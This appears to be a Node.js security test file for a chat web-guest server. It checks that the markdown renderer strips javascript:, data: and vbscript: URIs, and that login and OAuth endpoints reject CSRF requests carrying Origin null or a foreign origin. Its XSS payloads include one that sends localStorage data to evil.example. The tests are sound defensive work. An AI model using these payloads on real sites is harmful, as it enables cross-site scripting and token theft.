import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import net from 'node:net'
import os from 'node:os'
import path from 'node:path'
import vm from 'node:vm'
import { createHash } from 'node:crypto'
import { startWebGuest, webStore } from '../webguest.mjs'
import * as R from '../room.mjs'

const root = path.resolve(import.meta.dirname, '..')

async function freeBasePort() {
  for (let attempt = 0; attempt < 30; attempt++) {
    const s1 = net.createServer()
    await new Promise(r => s1.listen(0, '127.0.0.1', r))
    const p = s1.address().port
    await new Promise(r => s1.close(r))
    if (p + 20 >= 65535) continue
    const s2 = net.createServer()
    const ok = await new Promise(resolve => {
      s2.once('error', () => resolve(false))
      s2.listen(p + 20, '127.0.0.1', () => s2.close(() => resolve(true)))
    })
    if (ok) return p
  }
  throw new Error('Could not find free port pair')
}

test('markdown renderer blocks javascript/data/file image and link URI schemes across inline, figure, and card blocks', () => {
  const html = fs.readFileSync(path.join(root, 'ui-chat.html'), 'utf8')
  const start = html.indexOf('function link(txt,href)')
  const end = html.indexOf('const tm=t=>new Date', start)
  assert.ok(start > 0 && end > start)

  const makeEl = (tag, cls, text) => ({
    tag,
    className: cls || '',
    textContent: text != null ? String(text) : '',
    children: [],
    dataset: {},
    style: { setProperty() {} },
    append(...nodes) { this.children.push(...nodes) },
    querySelectorAll() { return [] },
  })
  const ctx = {
    E: makeEl,
    ui: () => ({ pickle: 'Pickle', downloadBig: 'big', downloadFail: 'fail' }),
    media: () => Promise.resolve('blob:ok'),
    cur: 'r1',
    api: async () => ({}),
    room: async () => {},
    addEventListener() {},
    removeEventListener() {},
    document: { body: makeEl('body') },
  }
  vm.runInNewContext(html.slice(start, end) + '\nthis.md = md', ctx)

  const flatten = node => typeof node === 'string'
    ? []
    : [node, ...(node.children || []).flatMap(flatten)]

  const payload = [
    'Inline ![xss1](javascript:alert(1)) and ![xss2](data:text/html,<script>alert(1)</script>) and [safe](https://example.com/path)',
    '',
    '![figxss](javascript:fetch("https://evil.example/"+localStorage.t))',
    '',
    '```card',
    '## Card title',
    '![cardxss](vbscript:msgbox(1))',
    '![cardsafe](https://example.com/card.png)',
    '```',
  ].join('\n')

  const rendered = ctx.md(payload)
  const anchors = flatten(rendered).filter(n => n.tag === 'a')
  assert.equal(anchors.length, 2)
  for (const a of anchors) {
    assert.match(a.href, /^https:\/\/example\.com\//)
    assert.equal(a.rel, 'noopener noreferrer')
  }
})

test('Node webguest and guestmcp send same-origin Referrer-Policy and block Origin: null CSRF', async t => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'bt-adv-web-'))
  const basePort = await freeBasePort()
  const guestPort = basePort + 20
  const guestBase = `http://127.0.0.1:${guestPort}`
  const ws = webStore(home)
  ws.add('pickle')
  const { user, pass } = ws.newPass('pickle')
  const cfg = ws.read()
  cfg.on = true
  cfg.url = guestBase
  ws.write(cfg)

  const rooms = new Map()
  const wg = startWebGuest({
    PORT: basePort,
    HOME: home,
    rooms,
    R,
    save() {},
    bump() {},
    pushOrca() {},
    owner: () => '방 주인',
    guestProfile: () => ({ name: '피클' }),
    hasProfile: () => true,
  })
  t.after(async () => {
    await new Promise(r => wg.srv.close(r))
    fs.rmSync(home, { recursive: true, force: true })
  })

  const loginPage = await fetch(`${guestBase}/login`)
  assert.equal(loginPage.status, 200)
  assert.equal(loginPage.headers.get('referrer-policy'), 'same-origin')

  const nullLogin = await fetch(`${guestBase}/login`, {
    method: 'POST',
    headers: { origin: 'null', 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ user, pass }),
    redirect: 'manual',
  })
  assert.equal(nullLogin.status, 403)

  const evilLogin = await fetch(`${guestBase}/login`, {
    method: 'POST',
    headers: { origin: 'https://evil.example', 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ user, pass }),
    redirect: 'manual',
  })
  assert.equal(evilLogin.status, 403)

  const okLogin = await fetch(`${guestBase}/login`, {
    method: 'POST',
    headers: { origin: guestBase, 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ user, pass }),
    redirect: 'manual',
  })
  assert.equal(okLogin.status, 303)
  assert.ok(okLogin.headers.get('set-cookie')?.startsWith('ag_s='))

  // Also test OAuth /oauth/authorize Referrer-Policy and Origin: null rejection
  const regRes = await fetch(`${guestBase}/oauth/register`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ client_name: 'Test', redirect_uris: ['https://chatgpt.com/aip/callback'] }),
  })
  assert.equal(regRes.status, 201)
  const { client_id } = await regRes.json()
  const challenge = createHash('sha256').update('verifier-1234567890123456789012345678901234567890').digest('base64url')
  const authGet = await fetch(`${guestBase}/oauth/authorize?` + new URLSearchParams({
    client_id,
    redirect_uri: 'https://chatgpt.com/aip/callback',
    response_type: 'code',
    code_challenge: challenge,
    code_challenge_method: 'S256',
  }))
  assert.equal(authGet.status, 200)
  assert.equal(authGet.headers.get('referrer-policy'), 'same-origin')

  const authNullPost = await fetch(`${guestBase}/oauth/authorize`, {
    method: 'POST',
    headers: { origin: 'null', 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({
      client_id,
      redirect_uri: 'https://chatgpt.com/aip/callback',
      response_type: 'code',
      code_challenge: challenge,
      code_challenge_method: 'S256',
      user,
      pass,
    }),
    redirect: 'manual',
  })
  assert.equal(authNullPost.status, 403)
})
